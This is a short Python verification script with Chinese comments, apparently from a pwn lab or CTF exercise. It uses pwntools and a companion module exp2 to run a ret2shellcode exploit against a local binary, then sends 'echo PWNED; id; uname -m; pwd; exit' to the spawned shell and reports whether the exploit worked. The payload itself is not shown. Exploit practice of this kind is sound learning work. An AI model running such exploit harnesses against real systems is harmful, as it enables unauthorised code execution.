#!/usr/bin/env python3
"""非交互式验证 ret2shellcode 利用, 输出可直接作为证据保存。

用法: 在本目录执行 python3 verify.py
依赖: exp2.py
"""

import sys
import time

from pwn import *

import exp2


def main():
    p = process(exp2.BINARY)
    buf = exp2.exploit(p)
    # 稍等 shell 就绪, 避免命令与 payload 挤进同一次 stdio 读缓冲。
    time.sleep(0.3)
    p.sendline(b'echo PWNED; id; uname -m; pwd; exit')
    out = p.recvrepeat(2)
    text = out.decode('utf-8', 'replace')
    sys.stdout.write(text)
    ok = b'PWNED' in out and b'uid=' in out
    print(f'\n[verify] target buf = {buf:#x}, result = {"OK" if ok else "FAILED"}')
    return 0 if ok else 1


if __name__ == '__main__':
    sys.exit(main())
